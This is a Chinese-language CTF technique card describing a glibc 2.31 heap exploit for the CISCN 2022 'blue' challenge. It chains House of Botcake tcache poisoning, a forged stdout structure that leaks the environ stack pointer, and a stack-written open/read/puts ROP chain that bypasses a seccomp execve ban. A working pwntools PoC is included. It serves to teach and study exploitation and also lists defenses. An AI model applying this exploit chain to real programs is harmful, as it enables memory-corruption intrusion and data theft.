---
id: binary-pwn-heap-botcake-io-leak-environ-stack-orw
title: House of Botcake + 伪造 _IO_2_1_stdout 泄 environ：二次重叠把 ORW 链写到栈返回地址（seccomp 仅禁 execve）
type: scenario
domain: binary
path: binary/pwn/heap
technique: botcake-stdout-environ-leak-stack-orw
aliases:
- CISCN 2022 华东北分区赛 blue
- botcake 打栈
- stdout 伪造泄 environ
- seccomp 禁 execve ORW
- 堆题 IO leak 栈 ROP
tags:
- pwn
- heap
- glibc-2.31
- tcache
- house-of-botcake
- io-leak
- stdout
- environ
- stack-rop
- orw
- seccomp
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
affected_versions: glibc 2.29~2.31
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T22:36:04+08:00'
  notes: 已对照原文及 19 图核对；CISCN blue 链（botcake→伪 stdout 泄 environ→二次重叠改栈返回地址→ORW）与 exp 及 pwndbg 截图逐段一致，图19 证实 ORW 读出 flag；seccomp BPF 仅杀 execve 属实；affected_versions 按原文背景 glibc2.29~2.31 保留；同文 HGAME free_hook 路线已按 merge 跳过
---

## 一句话结论

在“只有一次 UAF free、一次 show、add 尺寸 ≤0x90、seccomp 仅禁 `execve`”的 glibc 2.31 堆题（CISCN 2022 华东北分区赛 blue）中，先用 House of Botcake 把 tcache fd 投毒到 `_IO_2_1_stdout_`，伪造 `_flags=0xfbad1887`、`_IO_write_base=environ`、`_IO_write_ptr=environ+8` 让下一次输出泄露栈上的 `environ` 指针；再制造一次重叠把 tcache fd 改成栈上返回地址，最后一次 `malloc` 写入 `open/read/puts` 的 ORW 链，函数返回后直接读 flag（execve 被 seccomp 杀死，只能 ORW）。

## 原理

- **程序约束**：`add` 申请 size ≤0x90；`delete` 正常置空；隐藏功能 `UAF()` 只允许执行一次，直接 `free(notes[idx])` 不置空指针；`show` 只允许一次；沙箱 BPF：x86_64 下 `execve`（0x3b）→ KILL，其余系统调用 ALLOW，因此最终必须 `open/read/puts`（ORW）而不能弹 shell。
- **Botcake 第一步（造重叠 + 泄 libc）**：申请 7 个 0x90 块填满 tcache，再申请目标块 A（0x80 请求 → 0x90 chunk）与相邻前块 P；`UAF(A)` 使 A 进 unsorted bin（tcache 满、不写 key）；唯一一次 `show(A)` 读 fd/bk（main_arena+96，偏移 `0x1ecbe0`）得 libc 基址；`delete(P)` 与 A 合并成 0x120 unsorted 块；从 tcache `malloc(0x80)` 腾出槽位后 `delete(A)` 再次 free A —— A 同时留在 unsorted 合并块与 tcache 链中（botcake 完成）。
- **第一次切割投毒 stdout**：`malloc(0x70)` 与 `malloc(0x90, p64(0)+p64(0x91)+p64(stdout))`：后者从 0x120 合并块切出 0x90 chunk 落在 A 头部，恢复 A 的 `size=0x91` 并把 A 的 fd 指向 `_IO_2_1_stdout_`；tcache 0x90 链变为 `A → _IO_2_1_stdout_`。随后两次 `malloc(0x80)`：第一次返回 A（随便写），第二次返回 stdout。
- **stdout IO leak 为什么能泄栈**：`_IO_FILE` 输出时按 `[ _IO_write_base, _IO_write_ptr )` 区间写出缓冲内容；把 `_flags` 置为带 `_IO_CURRENTLY_PUTTING` 等位的 `0xfbad1887`，清零 `_IO_read_ptr/_IO_read_end/_IO_read_base`，并设 `_IO_write_base=environ`、`_IO_write_ptr=environ+8`，下一次 `puts` 就会把 libc 全局变量 `environ`（指向栈上环境变量区）的 8 字节指针原样输出，从而得到栈地址；`stack_addr = leak - 0x128` 对应程序返回地址减 0x8（-0x8 处用来写 `"./flag\0"` 字符串）。
- **第二次重叠 + 栈上写 ORW**：`delete(3)`、`delete(2)` 制造新的 free 链/重叠，`malloc(0x90, p64(0)+p64(0x91)+p64(stack_addr))` 把某个 freed chunk 的 fd 改为栈返回地址；`malloc(0x80)` 取走该块，再 `malloc(0x80, pl)` 返回栈地址并写入 ROP：`"./flag\0"` + `pop rdi; flag_addr; pop rsi; 0; open` + `pop rdi; 3; pop rsi; buf; pop rdx; 0x50; read` + `pop rdi; buf; puts`。程序返回时执行 ORW，把 flag 内容打印出来。
- **版本边界**：glibc 2.31 无 safe-linking，tcache fd 可明文指向 libc/栈地址；2.32+ 需要对 fd 做 `(addr>>12)^ptr` 编码并先泄露堆地址，且 stdout 伪造受 vtable/校验影响。

## 触发条件

- glibc 2.29～2.31（tcache key、无 safe-linking）。
- 存在至少一次可重复 free 的 UAF（或 delete 不清指针），能填满 tcache 并完成 botcake。
- 无 edit/无常规 show 或 show 次数受限，需要 IO leak 获取 libc（本例 show 仅一次，用于泄 libc；environ 通过伪 stdout 泄）。
- seccomp 等沙箱禁止 `execve` 或目标环境无法弹 shell，需要 ORW。
- 能制造第二次堆重叠或再投毒一次 tcache fd。

## 利用步骤

1. 填满 0x90 tcache（7 个），申请 A 与相邻 P、以及后续备用块。
2. `UAF(A)` 入 unsorted，`show(A)` 泄 libc；`delete(P)` 合并；`malloc` 腾槽后 `delete(A)` 完成 botcake。
3. `malloc(0x70)`、`malloc(0x90, p64(0)+p64(0x91)+p64(stdout))` 切割合并块，把 A 的 fd 改为 stdout。
4. 两次 `malloc(0x80)`：第一次占 A，第二次占 stdout；写入伪 `_IO_FILE`（`0xfbad1887` + `environ`/`environ+8`），触发输出泄栈地址，算 `stack_addr`。
5. `delete` 两个重叠块制造第二次重叠，`malloc(0x90, p64(0)+p64(0x91)+p64(stack_addr))` 改 fd 为栈返回地址；`malloc(0x80)` 占位，`malloc(0x80, orw)` 写 ROP。
6. 退出/返回时执行 ORW 读 flag。

## PoC

```python
# glibc 2.31, add size<=0x90, UAF() 一次, show 一次, seccomp 仅禁 execve
for i in range(7): add(0x80, 'aaaa')          # 填 tcache
add(0x80, 'aaaa'); add(0x80, 'aaaa'); add(0x80, 'aaaa'); add(0x10, 'aaaa')
for i in range(7): delete(i)

UAF(8); show(8)
libc_base = u64(p.recvuntil('\x7f')[-6:].ljust(8, b'\x00')) - 0x1ecbe0
stdout    = libc_base + libc.sym['_IO_2_1_stdout_']
environ   = libc_base + libc.sym['environ']

delete(7)                                     # 与 8 合并
add(0x80, 'aaaa')                             # 腾 tcache 槽
delete(8)                                     # botcake: 8 进 tcache

add(0x70, 'aaaa')                             # 第一次切割
add(0x90, p64(0) + p64(0x91) + p64(stdout))   # 8->fd = stdout
add(0x80, 'aaaa')
add(0x80, p64(0xfbad1887) + p64(0)*3 + p64(environ) + p64(environ+8))
stack_addr = u64(p.recvuntil('\x7f')[-6:].ljust(8, b'\x00')) - 0x128

delete(3); delete(2)
add(0x90, p64(0) + p64(0x91) + p64(stack_addr))  # 第二次改 fd 到栈
add(0x80, 'aaaa')

pl  = b'./flag\x00\x00'
pl += p64(pop_rdi) + p64(stack_addr) + p64(pop_rsi) + p64(0) + p64(open_addr)
pl += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(stack_addr + 0x200) + p64(pop_rdx) + p64(0x50) + p64(read_addr)
pl += p64(pop_rdi) + p64(stack_addr + 0x200) + p64(puts_addr)
add(0x80, pl)
```

## 变体与关联

- 同文 HGAME 2023 week2 new_fast_note 用同一“切割合并块改写 tcache fd”原语，但直接打 `__free_hook`（有 show，无需 IO leak），该简化路线与库内 `binary-pwn-heap-house-of-botcake-second-poisoning-io-leak-freehook`、`binary-pwn-heap-house-of-botcake-tcache-poison` 同链，不单独成卡。
- 库内 `binary-pwn-heap-house-of-botcake-second-poisoning-io-leak-freehook` 同为“botcake + 伪 stdout IO leak + 二次投毒”，但无 show、最终打 `__free_hook`；本篇最终目标是栈返回地址 + ORW，且受 seccomp 约束，PoC/环境不同。
- 栈 ROP 部分与 `binary-pwn-heap-glibc238-offby-null-largebin-tcache-perthread-stdout-stack-rop` 的“stdout 泄 environ → 栈写 ROP”终点相似，但入口原语是 off-by-null/largebin，本卡入口是 botcake。

## 检测与防御

- 程序侧：禁止一次性 UAF、delete 置空指针、限制 free 次数；升级 glibc ≥2.32（safe-linking + 随机 tcache key）并启用 IO 加固（`_IO_vtable_check`、FILE 结构校验）。
- 沙箱不能替代内存安全：本例 seccomp 禁 execve 仍被 ORW 读出 flag，敏感文件权限与最小化 fd 同样重要。
- 对 CTF 题目复现时注意本卡为教学用途，勿在真实环境运行。
